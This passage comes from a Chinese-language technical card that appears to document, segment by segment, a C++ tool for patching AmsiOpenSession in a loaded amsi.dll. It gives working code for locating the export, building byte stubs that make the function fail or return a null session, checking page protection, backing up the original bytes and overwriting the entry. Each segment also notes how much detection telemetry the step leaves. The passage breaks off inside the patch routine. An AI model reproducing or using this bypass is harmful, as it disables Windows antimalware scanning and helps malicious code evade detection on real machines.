        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// MiniJson：仅标准库的最小严格 JSON 校验器；s 为配置文本引用，p 为游标，depth 限制嵌套防栈耗尽。
// badType 标记本卡字段值非字符串；三个 has*/字符串成员保存提取出的配置值；构造不复制文本。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    bool badType = false, hasUnknown = false;
    bool hasPatchMode = false, hasScanString = false, hasLevel = false;
    std::string patchMode, scanString, level;
    explicit MiniJson(const std::string& t) : s(t) {}
    // ws：跳过 JSON 允许的空白字符，不改变其他字符
    void ws() { while (p < s.size() && std::isspace(static_cast<unsigned char>(s[p]))) ++p; }
    // lit：在游标处匹配 true/false/null 字面量，成功前移游标并返回 true
    bool lit(const char* v) { size_t n = std::strlen(v); if (s.compare(p, n, v)) return false; p += n; return true; }
    // hex4：读取 4 位十六进制码元并写入 out；字符非法或剩余不足返回 false
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s[p++]; int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把 \uXXXX 解码出的码点按 1–4 字节 UTF-8 追加到 out，无失败分支
    static void appendUtf8(std::string& o, unsigned int cp) {
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 1; k < n; ++k)
            o += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        o += static_cast<char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))));
    }
    // parseString：解析双引号起始的 JSON 字符串并解码转义写入 out；未闭合、控制字符、非法转义或孤立代理返回 false
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p++] != '"') return false;
        out.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // 原始控制字符非法
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            // 反斜杠后必须为合法转义类型
            char e = s[p++];
            switch (e) {
                case '"': out += '"'; break; case '\\': out += '\\'; break;
                case '/': out += '/'; break; case 'b': out += '\b'; break;
                case 'f': out += '\f'; break; case 'n': out += '\n'; break;
                case 'r': out += '\r'; break; case 't': out += '\t'; break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {  // 高代理须跟低代理组成代理对
                        if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                        p += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理非法
                    appendUtf8(out, cp); break;
                }
                default: return false;
            }
        }
        return false;
    }
    // digits / parseNumber：按 RFC 8259 校验十进制数字词法（禁止前导零），只验语法不转数值
    bool digits() {
        if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
        while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
        return true;
    }
    bool parseNumber() {
        if (p < s.size() && s[p] == '-') ++p;
        if (p < s.size() && s[p] == '0') ++p; else if (!digits()) return false;
        if (p < s.size() && s[p] == '.') { ++p; if (!digits()) return false; }
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            if (!digits()) return false;
        }
        return true;
    }
    // parseValue：递归解析任意 JSON 值；对象分支拒绝重复键并提取本卡三个字符串字段，超过 64 层返回 false
    bool parseValue() {
        if (++depth > 64) return false;
        ws(); bool ok = false;
        if (p < s.size()) {
            char c = s[p]; std::string tmp;
            if (c == '{') {
                ++p; ws(); std::vector<std::string> keys; ok = true;
                if (p < s.size() && s[p] == '}') ++p;
                else for (;;) {
                    std::string key;
                    ws(); if (!parseString(key) ||
                              std::find(keys.begin(), keys.end(), key) != keys.end()) { ok = false; break; }
                    keys.push_back(key); ws();
                    if (p >= s.size() || s[p++] != ':') { ok = false; break; }
                    ws();
                    // 仅提取本卡用的三个字段；其余键只校验语法
                    std::string* target = nullptr; bool* has = nullptr;
                    if (key == "patch_mode") { target = &patchMode; has = &hasPatchMode; }
                    else if (key == "scan_string") { target = &scanString; has = &hasScanString; }
                    else if (key == "log_level") { target = &level; has = &hasLevel; }
                    if (target) {
                        *has = true;
                        // 非字符串值置 badType 并继续完整语法校验，以区分类型错与语法错
                        if (p < s.size() && s[p] == '"') { if (!parseString(*target)) { ok = false; break; } }
                        else { badType = true; if (!parseValue()) { ok = false; break; } }
                    } else {
                        // 未知字段只做语法校验并置 hasUnknown，不打印字段名与值
                        hasUnknown = true;
                        if (!parseValue()) { ok = false; break; }
                    }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == '}') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '[') {
                ++p; ws(); ok = true;
                if (p < s.size() && s[p] == ']') ++p;
                else for (;;) {
                    if (!parseValue()) { ok = false; break; }
                    ws(); if (p >= s.size()) { ok = false; break; }
                    if (s[p] == ',') { ++p; continue; }
                    if (s[p] == ']') { ++p; break; }
                    ok = false; break;
                }
            } else if (c == '"') ok = parseString(tmp);
            else if (c == 't') ok = lit("true");
            else if (c == 'f') ok = lit("false");
            else if (c == 'n') ok = lit("null");
            else ok = parseNumber();
        }
        --depth;
        return ok;
    }
    // parse：整个配置入口；要求解析完顶层值并恰好消费到文本末尾，否则尾随内容判失败
    bool parse() { ws(); return parseValue() && (ws(), p == s.size()); }
};
```
条件：见卡头前提；本段另需输入文本已排除 UTF-8 BOM 且不超过 1 MiB；`MiniJson` 持有文本引用，调用期间文本须有效。
检测/噪声：无独立行为，随主流程（配置合并）触发；纯内存解析，不产生文件、进程或内存保护事件。

### 4. System32 路径校验与磁盘文件读取

本段提供 `modulePath`、`isSystem32Path` 与 `readFileBytes`：`modulePath` 动态扩容读取已加载 `amsi.dll` 的完整路径，`isSystem32Path` 以 `GetSystemDirectoryW` 为前缀核对加载来源，`readFileBytes` 以分块方式读取磁盘 `amsi.dll` 或备份文本文件并限制大小上限。加载路径来自实际模块而不是硬编码文件名，确保后续磁盘字节比对针对的是当前进程真正映射的文件。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 4/14 段：System32 路径校验与磁盘文件读取
// modulePath：读取 HMODULE 对应的完整路径；输入模块句柄，返回 UTF-16 路径，失败返回空串。
std::wstring modulePath(HMODULE mod) {
    if (!mod) return {};
    // 动态扩容缓冲，避免长路径截断
    std::vector<wchar_t> buf(MAX_PATH);
    for (;;) {
        DWORD n = GetModuleFileNameW(mod, buf.data(), static_cast<DWORD>(buf.size()));
        if (n == 0) return {};
        if (n < buf.size()) { buf.resize(n); return std::wstring(buf.begin(), buf.end()); }
        // 缓冲不足时翻倍重试，最多 32768 字符
        if (buf.size() >= 32768) return {};
        buf.resize(buf.size() * 2);
    }
}
// isSystem32Path：核对模块路径位于 GetSystemDirectoryW 返回的系统目录内；输入路径，返回布尔值。
// 统一转小写做前缀比较并补齐目录分隔符，避免同前缀目录误判；不依赖调用方权限。
bool isSystem32Path(const std::wstring& path) {
    std::vector<wchar_t> sys(MAX_PATH);
    DWORD n = GetSystemDirectoryW(sys.data(), static_cast<DWORD>(sys.size()));
    if (!n || n >= sys.size()) return false;
    std::wstring p(path), s(sys.data(), n);
    // 仅做 ASCII 大小写折叠（盘符/目录名），保留其余字符
    for (wchar_t& c : p) if (c >= L'A' && c <= L'Z') c = c - L'A' + L'a';
    for (wchar_t& c : s) if (c >= L'A' && c <= L'Z') c = c - L'A' + L'a';
    if (s.empty() || s.back() != L'\\') s += L'\\';
    // 要求路径严格长于系统目录且前缀一致，且文件名部分非空
    return p.size() > s.size() && p.compare(0, s.size(), s) == 0;
}
// readFileBytes：分块读取磁盘文件到 out，限制 maxBytes；成功 true，失败通过 winError 回传 Win32 错误码。
// 超限、权限拒绝与读取失败分别由调用方归 E_VERIFY/E_PERM/E_INTERNAL。
bool readFileBytes(const std::wstring& path, DWORD maxBytes, std::vector<BYTE>& out, DWORD& winError) {
    out.clear();
    // 只读共享打开；文件不存在或拒绝访问均通过 winError 返回
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { winError = GetLastError(); return false; }
    BYTE buf[8192]; DWORD got = 0;
    for (;;) {
        // 每次读 8 KiB，避免按未知文件大小一次性分配
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
            winError = GetLastError(); CloseHandle(h); return false;
        }
        if (got == 0) break;  // EOF
        // 超过上限即停止，防止异常大文件耗尽内存
        if (out.size() + got > maxBytes) {
            winError = ERROR_INSUFFICIENT_BUFFER; CloseHandle(h); return false;
        }
        out.insert(out.end(), buf, buf + got);
    }
    CloseHandle(h);
    winError = ERROR_SUCCESS;
    return true;
}
```
条件：见卡头前提；本段另需 `amsi.dll` 已加载到当前进程且磁盘文件可读；`GetSystemDirectoryW` 需要系统目录路径存在。
检测/噪声：`GetModuleFileNameW`/`GetSystemDirectoryW` 为只读查询；`CreateFileW` 读取磁盘 `amsi.dll` 或备份文件可能形成文件读取审计记录（取决于主机配置），不改写目标文件。

### 5. 磁盘 PE 导出表解析与入口字节基线

本段从第 4 段读出的磁盘 `amsi.dll` 字节中解析 PE32+/PE32 头、节表与导出目录，定位 `AmsiOpenSession` 的导出 RVA 并换算为文件偏移，取出与内存入口对照的磁盘基线字节。导出转发（RVA 落在导出目录内）与边界越界均判失败，防止把错误偏移当作原字节写入。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 5/14 段：磁盘 PE 导出表解析与入口字节基线
// rd16 / rd32：从磁盘映像缓冲读取小端 16/32 位整数；越界时返回 false，调用方归 E_VERIFY。
bool rd16(const std::vector<BYTE>& b, size_t off, WORD& v) {
    if (off > b.size() || b.size() - off < 2) return false;
    v = static_cast<WORD>(b[off] | (static_cast<WORD>(b[off + 1]) << 8));
    return true;
}
bool rd32(const std::vector<BYTE>& b, size_t off, DWORD& v) {
    if (off > b.size() || b.size() - off < 4) return false;
    v = static_cast<DWORD>(b[off]) | (static_cast<DWORD>(b[off + 1]) << 8) |
        (static_cast<DWORD>(b[off + 2]) << 16) | (static_cast<DWORD>(b[off + 3]) << 24);
    return true;
}
// rvaToFileOffset：按 PE 节表把 RVA 换算为磁盘文件偏移；命中文件头时按 1:1 映射，越界返回 false。
bool rvaToFileOffset(const std::vector<BYTE>& b, DWORD rva, size_t& off) {
    WORD sections = 0, optSize = 0; DWORD nt = 0, magic = 0;
    // DOS 头 e_magic/e_lfanew 与 NT 签名依次校验
    if (!rd32(b, 0x3C, nt)) return false;
    WORD dosMagic = 0;
    if (!rd16(b, 0, dosMagic) || dosMagic != 0x5A4D) return false;
    DWORD ntSig = 0;
    if (!rd32(b, nt, ntSig) || ntSig != 0x4550) return false;
    // COFF 头位于 nt+4：NumberOfSections 在 +2，SizeOfOptionalHeader 在 +16
    if (!rd16(b, nt + 4 + 2, sections) || !rd16(b, nt + 4 + 16, optSize)) return false;
    size_t opt = static_cast<size_t>(nt) + 24;
    if (!rd16(b, opt, magic)) return false;
    // 先确认可选头magic有效，再按 PE32+/PE32 定位节表；导出表解析在 exportRvaFromDisk 中完成
    if (magic != 0x20B && magic != 0x10B) return false;
    size_t secTable = opt + optSize;
    // 逐节检查 RVA 是否落在 [VirtualAddress, VirtualAddress + max(VirtualSize, SizeOfRawData))
    for (WORD i = 0; i < sections; ++i) {
        size_t sh = secTable + static_cast<size_t>(i) * 40;
        DWORD vsize = 0, va = 0, rawSize = 0, rawPtr = 0;
        if (!rd32(b, sh + 8, vsize) || !rd32(b, sh + 12, va) ||
            !rd32(b, sh + 16, rawSize) || !rd32(b, sh + 20, rawPtr)) return false;
        DWORD span = std::max(vsize, rawSize);
        if (rva >= va && rva < va + span) {
            DWORD delta = rva - va;
            // 仅允许落在原始文件数据范围内
            if (delta >= rawSize) return false;
            off = static_cast<size_t>(rawPtr) + delta;
            return off <= b.size();
        }
    }
    // 位于节表之前的 PE 头按 1:1 映射
    if (rva < secTable && rva <= b.size()) { off = rva; return true; }
    return false;
}
// exportRvaFromDisk：在磁盘映像导出表中查找目标函数名并返回其 RVA；找不到、转发导出或越界返回 false。
bool exportRvaFromDisk(const std::vector<BYTE>& b, const char* name, DWORD& funcRva) {
    WORD dosMagic = 0; DWORD nt = 0, ntSig = 0, magic = 0, exportDirRva = 0, exportDirSize = 0;
    // 校验 DOS/NT 签名并定位数据目录第 0 项（导出表）
    if (!rd16(b, 0, dosMagic) || dosMagic != 0x5A4D || !rd32(b, 0x3C, nt) ||
        !rd32(b, nt, ntSig) || ntSig != 0x4550) return false;
    size_t opt = static_cast<size_t>(nt) + 24;
    if (!rd16(b, opt, magic) || (magic != 0x20B && magic != 0x10B)) return false;
    size_t dirBase = opt + (magic == 0x20B ? 112 : 96);
    if (!rd32(b, dirBase, exportDirRva) || !rd32(b, dirBase + 4, exportDirSize) || !exportDirRva) return false;
    size_t expOff = 0;
    if (!rvaToFileOffset(b, exportDirRva, expOff)) return false;
    DWORD numNames = 0, addrFuncs = 0, addrNames = 0, addrOrds = 0;
    // 导出目录：NumberOfNames +20、AddressOfFunctions +28、AddressOfNames +32、AddressOfNameOrdinals +36
    if (!rd32(b, expOff + 20, numNames) || !rd32(b, expOff + 28, addrFuncs) ||
        !rd32(b, expOff + 32, addrNames) || !rd32(b, expOff + 36, addrOrds)) return false;
    size_t namesOff = 0, ordsOff = 0, funcsOff = 0;
    if (!rvaToFileOffset(b, addrNames, namesOff) || !rvaToFileOffset(b, addrOrds, ordsOff) ||
        !rvaToFileOffset(b, addrFuncs, funcsOff)) return false;
    // 线性遍历导出名表，按精确字符串匹配
    for (DWORD i = 0; i < numNames; ++i) {
        DWORD nameRva = 0; size_t nameOff = 0;
        if (!rd32(b, namesOff + static_cast<size_t>(i) * 4, nameRva) ||
            !rvaToFileOffset(b, nameRva, nameOff)) return false;
        if (nameOff >= b.size() || std::strcmp(reinterpret_cast<const char*>(b.data() + nameOff), name)) continue;
        WORD ord = 0;
        if (!rd16(b, ordsOff + static_cast<size_t>(i) * 2, ord)) return false;
        DWORD rva = 0;
        if (!rd32(b, funcsOff + static_cast<size_t>(ord) * 4, rva) || !rva) return false;
        // 转发导出的 RVA 落在导出目录区间内，本卡拒绝处理
        if (rva >= exportDirRva && rva < exportDirRva + exportDirSize) return false;
        funcRva = rva;
        return true;
    }
    return false;
}
// diskEntryBytes：按 RVA 从磁盘映像读取 needLen 字节入口基线；越界或不可解析返回空向量。
std::vector<BYTE> diskEntryBytes(const std::vector<BYTE>& disk, DWORD rva, DWORD needLen) {
    size_t off = 0;
    std::vector<BYTE> out;
    if (!rvaToFileOffset(disk, rva, off) || off > disk.size() || disk.size() - off < needLen) return out;
    out.assign(disk.begin() + off, disk.begin() + off + needLen);
    return out;
}
```
条件：见卡头前提；本段另需磁盘 `amsi.dll` 已由第 4 段读入且文件大小不超过 16 MiB；仅解析标准 PE 导出表，不处理转发导出与异常重定位。
检测/噪声：无独立行为，随主流程（模块基线核对与 `--restore`）触发；纯内存解析，不产生系统事件。

### 6. 空会话桩与两方案补丁字节构造

本段定义 `NullSessionStub`（方案 B 的跳入目标）、`modeOf` 与 `buildPatchBytes`。方案 A 写入 6 字节 `B8 57 00 07 80 C3`；方案 B 写入 12 字节 `48 B8 <imm64> FF E0`，其中 `<imm64>` 是本进程内 `NullSessionStub` 的绝对地址；桩检查 `RDX` 非空后置 `*amsiSession = nullptr` 并返回 `S_OK`。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 6/14 段：空会话桩与两方案补丁字节构造
// modeOf：把配置字符串映射为 PatchMode；输入模式名，返回 bool 表示是否为合法枚举，非法时模式保持默认。
bool modeOf(const std::string& s, PatchMode& out) {
    if (s == "fail") { out = PatchMode::Fail; return true; }
    if (s == "null-session") { out = PatchMode::NullSession; return true; }
    return false;
}
// NullSessionStub：方案 B 跳入的目标函数，位于本 EXE 的 MEM_IMAGE 代码页。
// x64 ABI：RCX=amsiContext（不使用）、RDX=HAMSISESSION*；置空输出会话并返回 S_OK，RDX 为空则返回 E_INVALIDARG。
// 不调用 AmsiCloseSession/AmsiUninitialize，也不修改 amsiContext，避免破坏宿主清理流程。
__declspec(noinline) HRESULT WINAPI NullSessionStub(HAMSICONTEXT amsiContext, HAMSISESSION* amsiSession) {
    UNREFERENCED_PARAMETER(amsiContext);
    // 防御性检查：输出指针为空时不能解引用，按无效参数返回
    if (!amsiSession) return kEInvalidArg;
    // 只把会话句柄置空，返回成功；调用方后续扫描行为取决于宿主实现
    *amsiSession = nullptr;
    return S_OK;
}
// isNullSessionPatch：按 48 B8 .. .. FF E0 形态识别方案 B 已写入的桩，不依赖桩的具体地址。
bool isNullSessionPatch(const std::vector<BYTE>& mem) {
    return mem.size() == kPatchNullSessionLen && mem[0] == 0x48 && mem[1] == 0xB8 &&
           mem[10] == 0xFF && mem[11] == 0xE0;
}
// buildPatchBytes：按模式构造入口桩并写入 plan；输入 PatchMode，输出 plan.Patch/PatchLen/Mode。
// 方案 A：B8 57 00 07 80 C3（mov eax, 0x80070057; ret）；方案 B：48 B8 <imm64> FF E0（mov rax, imm64; jmp rax）。
void buildPatchBytes(PatchMode mode, PatchPlan& plan) {
    plan.Mode = mode;
    std::fill(std::begin(plan.Patch), std::end(plan.Patch), static_cast<BYTE>(0x90));
    // 方案 A 与方案 B 的字节长度不同，统一先按长度初始化为 NOP 便于差异比对
    if (mode == PatchMode::Fail) {
        // B8=mov eax,imm32；57 00 07 80 为小端 E_INVALIDARG；C3=ret（x64 由调用方清栈）
        const BYTE stub[] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
        plan.PatchLen = kPatchFailLen;
        std::copy(std::begin(stub), std::end(stub), plan.Patch);
    } else {
        // 48 B8 为 mov rax,imm64；紧跟 8 字节小端绝对地址；FF E0 为 jmp rax
        UINT_PTR addr = reinterpret_cast<UINT_PTR>(&NullSessionStub);
        plan.Patch[0] = 0x48; plan.Patch[1] = 0xB8;
        // 逐字节拆出 64 位地址的小端表示，不依赖结构体对齐
        for (int i = 0; i < 8; ++i)
            plan.Patch[2 + i] = static_cast<BYTE>((addr >> (8 * i)) & 0xFF);
        plan.Patch[10] = 0xFF; plan.Patch[11] = 0xE0;
        plan.PatchLen = kPatchNullSessionLen;
    }
}
```
条件：见卡头前提；本段另需 x64 构建，且 `NullSessionStub` 所在代码页在补丁存在期内保持可执行；`--selftest` 只计算字节、不写入内存。
检测/噪声：无独立行为，随主流程（补丁应用与只读自检）触发；方案 A 产生固定 6 字节特征，方案 B 产生含本进程 EXE 代码地址的 12 字节跳转桩，两者均可在内存中与磁盘导出入口比对。

### 7. 页基线查询与可执行保护校验

本段以 `VirtualQuery` 核对 `AmsiOpenSession` 入口所在页是已提交的 `MEM_IMAGE` 且保护可执行，输出 `PageBaseline` 供 `VirtualProtect` 按页改保护与按 `old` 恢复。原页保护不是 `PAGE_EXECUTE_READ` 时仅记 WARN，不假设固定 `0x20`，恢复一律使用 `VirtualProtect` 返回的 `old`。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 7/14 段：页基线查询与可执行保护校验
// isExecutableProtect：判断页保护是否可执行（RX/RWX/WC+执行/仅执行），非可执行页拒绝改写。
bool isExecutableProtect(DWORD protect) {
    return protect == PAGE_EXECUTE_READ || protect == PAGE_EXECUTE_READWRITE ||
           protect == PAGE_EXECUTE_WRITECOPY || protect == PAGE_EXECUTE;
}
// queryPageBaseline：核对 addr 起 needLen 字节落在已提交 MEM_IMAGE 可执行区域内，并输出页基线。
// 输入 addr/needLen，输出 bl 与 winError；任一校验失败返回 false，调用方按 E_VERIFY 拒绝且不改保护。
bool queryPageBaseline(PVOID addr, SIZE_T needLen, PageBaseline& bl, DWORD& winError) {
    MEMORY_BASIC_INFORMATION mbi{};
    // VirtualQuery 必须返回完整结构，否则视为查询失败
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi)) {
        winError = GetLastError(); return false;
    }
    // 页必须已提交且属于映像文件，排除私有或保留区
    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE || !isExecutableProtect(mbi.Protect)) {
        winError = ERROR_INVALID_PARAMETER; return false;
    }
    ULONG_PTR base = reinterpret_cast<ULONG_PTR>(mbi.BaseAddress);
    ULONG_PTR a = reinterpret_cast<ULONG_PTR>(addr);
    // VirtualQuery 的 BaseAddress 可能低于查询地址，先算区域内偏移
    SIZE_T off = static_cast<SIZE_T>(a - base);
    if (off >= mbi.RegionSize || mbi.RegionSize - off < needLen) {
        winError = ERROR_INVALID_PARAMETER; return false;
    }
    bl.Base = mbi.BaseAddress; bl.RegionSize = mbi.RegionSize; bl.Protect = mbi.Protect;
    winError = ERROR_SUCCESS;
    // 原页保护非 RX 时记录告警；后续仍按 VirtualProtect 返回的 old 恢复，不硬编码 RX
    if (bl.Protect != PAGE_EXECUTE_READ) {
        char h[16]; std::snprintf(h, sizeof(h), "0x%lX", static_cast<unsigned long>(bl.Protect));
        emitLog(2, "WARN", "baseline.not_rx", 0,
                std::string("entry page protect is not RX; will restore using old protect: ") + h);
    }
    return true;
}
```
条件：见卡头前提；本段另需入口地址已通过 `GetProcAddress("AmsiOpenSession")` 取得；`VirtualQuery` 为只读查询，不修改页保护。
检测/噪声：无独立修改行为，随主流程（补丁应用）触发；`baseline.not_rx` 仅为本程序日志，页保护非 RX 常由 EDR 钩子或特定构建造成，需结合入口字节比对判读。

### 8. 备份文件十六进制读写

本段实现入口原字节的持久化备份与读取：`hexDecode`、`writeBackup` 把 RVA 与原字节写成两行十六进制文本（仅当前用户可读写路径），`readBackup` 解析该格式供 `--restore` 使用。备份只含 RVA 与不超过 12 字节的原入口字节，不写地址、测试串或凭据。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 8/14 段：备份文件十六进制读写
// hexDecode：把 len*2 位十六进制文本解码到 out，容量 cap；输入非法字符或长度不符返回 false。
bool hexDecode(const std::string& hex, BYTE* out, SIZE_T cap, SIZE_T len) {
    if (hex.size() != len * 2 || cap < len) return false;
    // 逐字符解析高位与低位十六进制，拒绝任何非十六进制字符
    for (SIZE_T i = 0; i < len; ++i) {
        auto nib = [](char c) -> int {
            return std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
                   (c >= 'A' && c <= 'F') ? c - 'A' + 10 :
                   (c >= 'a' && c <= 'f') ? c - 'a' + 10 : -1;
        };
        int hi = nib(hex[2 * i]), lo = nib(hex[2 * i + 1]);
        if (hi < 0 || lo < 0) return false;
        out[i] = static_cast<BYTE>((hi << 4) | lo);
    }
    return true;
}
// writeBackup：把 RVA 与原字节写入 path；输入路径、RVA、字节指针与长度，成功 true，失败经 winError 回传错误码。
// 文本格式固定两行：RVA=0xXXXXXXXX\r\nBYTES=<大写十六进制>\r\n；不含内存地址与测试内容。
bool writeBackup(const std::string& path, DWORD rva, const BYTE* bytes, DWORD len, DWORD& winError) {
    std::string hex = hexText(bytes, len);
    char hdr[64]; std::snprintf(hdr, sizeof(hdr), "RVA=0x%08lX\r\n", static_cast<unsigned long>(rva));
    std::string content = std::string(hdr) + "BYTES=" + hex + "\r\n";
    // 仅当前用户可读写方式覆盖创建备份文件
    HANDLE h = CreateFileW(toWide(path.c_str()).c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { winError = GetLastError(); return false; }
    DWORD written = 0;
    // 单次写入并检查实际字节数，防止部分写导致备份不可用
    BOOL ok = WriteFile(h, content.data(), static_cast<DWORD>(content.size()), &written, nullptr);
    // 写入调用失败回传 Win32 错误码；部分写显式回传 ERROR_INSUFFICIENT_BUFFER
    winError = !ok ? GetLastError() :
               (written == content.size() ? ERROR_SUCCESS : ERROR_INSUFFICIENT_BUFFER);
    CloseHandle(h);
    return ok && written == content.size();
}
// readBackup：读取并校验两行备份文本；len 输入为 bytes 容量、输出为实际字节数，输出 rva；失败返回 false。
bool readBackup(const std::string& path, DWORD& rva, BYTE* bytes, DWORD& len) {
    std::vector<BYTE> raw; DWORD err = 0;
    // 备份文本上限 4 KiB，由通用读取函数统一处理权限与大小
    if (!readFileBytes(toWide(path.c_str()), kMaxBackupBytes, raw, err)) return false;
    std::string text(raw.begin(), raw.end());
    // 分别定位 RVA 与 BYTES 行，缺少任一行即视为格式非法
    size_t rvaPos = text.find("RVA=0x"), bytesPos = text.find("BYTES=");
    if (rvaPos == std::string::npos || bytesPos == std::string::npos) return false;
    size_t i = rvaPos + 6; DWORD parsed = 0; int digits = 0;
    // 解析 1–8 位十六进制 RVA，遇到行尾或空白停止
    while (i < text.size() && digits < 8) {
        char c = text[i]; int d = std::isdigit(static_cast<unsigned char>(c)) ? c - '0' :
            (c >= 'A' && c <= 'F') ? c - 'A' + 10 : (c >= 'a' && c <= 'f') ? c - 'a' + 10 : -1;
        if (d < 0) break;
        parsed = (parsed << 4) | static_cast<unsigned int>(d); ++digits; ++i;
    }
    if (!digits) return false;
    // 取 BYTES= 之后的十六进制串到行尾（去掉 CR/LF 与空白）
    std::string hex;
    for (size_t k = bytesPos + 6; k < text.size() && text[k] != '\r' && text[k] != '\n'; ++k)
        if (!std::isspace(static_cast<unsigned char>(text[k]))) hex += text[k];
    // 十六进制长度必须为偶数且不超过容量，解码后回写实际字节数
    if (hex.size() % 2 || hex.size() / 2 > len || hex.empty()) return false;
    DWORD n = static_cast<DWORD>(hex.size() / 2);
    if (!hexDecode(hex, bytes, len, n)) return false;
    len = n; rva = parsed;
    return true;
}
```
条件：见卡头前提；本段另需 `--backup` 路径可写（`--restore` 时可读）且长度 ≤260 字符、不含 `..`；备份内容仅 6–12 字节原入口，不写入正式卡文档。
检测/噪声：写备份会产生一次本地文件创建与写入（取决于 EDR/审计配置）；备份文件只含 RVA 与入口原字节，不含测试串、地址、凭据或密钥；测试后按清理步骤删除。

### 9. 补丁应用、回读校验与回滚

本段是补丁主链：`readByteWindow`/`writeBytesVolatile` 用 `volatile` 读写避免编译器优化掉写入，`applyPatch` 核对内存与磁盘基线一致后写备份、改保护、覆写入口、调用 `FlushInstructionCache`、按 `old` 恢复并回读校验；`rollbackPatch` 在异常路径把原字节与 `old` 保护写回。内存与磁盘不一致且不是本卡补丁字节时直接判 `E_VERIFY`，避免覆盖 EDR 钩子。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 9/14 段：补丁应用、回读校验与回滚
// readByteWindow：从 addr  volatile 读取 n 字节；输入地址与长度，返回字节向量（失败返回空向量）。
std::vector<BYTE> readByteWindow(PVOID addr, SIZE_T n) {
    std::vector<BYTE> out(n);
    volatile BYTE* p = static_cast<volatile BYTE*>(addr);
    // 逐字节 volatile 读取，确保取得实际执行视角的入口字节
    for (SIZE_T i = 0; i < n; ++i) out[i] = p[i];
    return out;
}
// writeBytesVolatile：向 dst 写入 n 字节并加内存屏障，确保写入顺序与后续 FlushInstructionCache 可见。
void writeBytesVolatile(PVOID dst, const BYTE* src, SIZE_T n) {
    volatile BYTE* p = static_cast<volatile BYTE*>(dst);
    for (SIZE_T i = 0; i < n; ++i) p[i] = src[i];
    MemoryBarrier();
}
// protectErrorCode：把 VirtualProtect 的 Win32 错误码映射为 D02 退出码与短码，供异常抛出复用。
void protectErrorCode(DWORD err, int& code, const char*& shortCode) {
    // ACCESS_DENIED/NOACCESS 归权限不足，其余归内部错误
    code = (err == ERROR_ACCESS_DENIED || err == ERROR_NOACCESS) ? 4 : 2;
    shortCode = code == 4 ? "E_PERM" : "E_INTERNAL";
}
// applyPatch：核对基线后写入入口桩并恢复保护；输入入口、RVA 与 PatchPlan，输出 PatchState。
// 失败分支：页非法/磁盘入口不符/回读不符抛 E_VERIFY；改保护被拒抛 E_PERM 或 E_INTERNAL；
// 入口已是本卡补丁字节时记 patch.already_patched 并返回（state.Applied 保持 false，不覆盖备份）。
void applyPatch(PVOID entry, DWORD rva, const PatchPlan& plan, PatchState& state) {
    PageBaseline bl{}; DWORD qerr = 0;
    // 先做页基线查询，失败时不动任何内存
    if (!queryPageBaseline(entry, plan.PatchLen, bl, qerr))
        throw PatchError(3, "E_VERIFY", "entry page query failed: " + winErr(qerr));
    state.Entry = entry; state.PageBase = bl.Base; state.OldProtect = bl.Protect;
    state.PatchLen = plan.PatchLen; state.Rva = rva; state.Applied = false;
    // 读取当前内存入口与磁盘导出入口字节做跨视角比对
    std::vector<BYTE> mem = readByteWindow(entry, plan.PatchLen);
    std::vector<BYTE> disk = diskEntryBytes(plan.DiskBytes, rva, plan.PatchLen);
    if (disk.size() != plan.PatchLen)
        throw PatchError(3, "E_VERIFY", "disk export entry bytes unavailable");
    if (mem != disk) {
        // 幂等识别：方案 A 固定字节或方案 B 跳转形态已存在时仅记录，不覆盖备份
        bool sameFail = plan.PatchLen == kPatchFailLen &&
